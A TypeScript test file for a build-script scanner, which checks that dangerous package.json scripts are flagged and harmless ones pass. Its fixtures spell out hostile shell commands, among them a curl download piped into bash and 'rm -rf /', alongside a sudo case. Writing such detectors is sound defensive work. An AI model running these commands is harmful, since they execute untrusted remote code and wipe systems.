import assert from 'node:assert';
import { test } from 'node:test';
import { BuildScriptScanner } from '../BuildScriptScanner';
import { ProjectContext } from '../types';

const context: ProjectContext = { projectId: 'p1', userId: 'u1', projectType: 'showcase-website' };

function pkgFile(scripts: Record<string, string>) {
  return { path: 'package.json', content: JSON.stringify({ name: 'demo', scripts }) };
}

test('flags a build script that pipes a remote download into bash', () => {
  const scanner = new BuildScriptScanner();
  const result = scanner.scan([pkgFile({ build: 'curl http://example.com/x.sh | bash && vite build' })], context);
  assert.strictEqual(result.violations.length, 1);
  assert.strictEqual(result.violations[0].severity, 'CRITICAL');
});

test('flags sudo usage in a script', () => {
  const scanner = new BuildScriptScanner();
  const result = scanner.scan([pkgFile({ start: 'sudo node server.js' })], context);
  assert.strictEqual(result.violations.length, 1);
  assert.strictEqual(result.violations[0].severity, 'HIGH');
});

test('flags a recursive delete from filesystem root', () => {
  const scanner = new BuildScriptScanner();
  const result = scanner.scan([pkgFile({ clean: 'rm -rf /' })], context);
  assert.strictEqual(result.violations.length, 1);
  assert.strictEqual(result.violations[0].severity, 'CRITICAL');
});

test('ignores a normal build script', () => {
  const scanner = new BuildScriptScanner();
  const result = scanner.scan([pkgFile({ build: 'tsc -p . && vite build', dev: 'vite' })], context);
  assert.strictEqual(result.violations.length, 0);
});

test('does not flag rm -rf on a relative build directory', () => {
  const scanner = new BuildScriptScanner();
  const result = scanner.scan([pkgFile({ clean: 'rm -rf dist' })], context);
  assert.strictEqual(result.violations.length, 0);
});
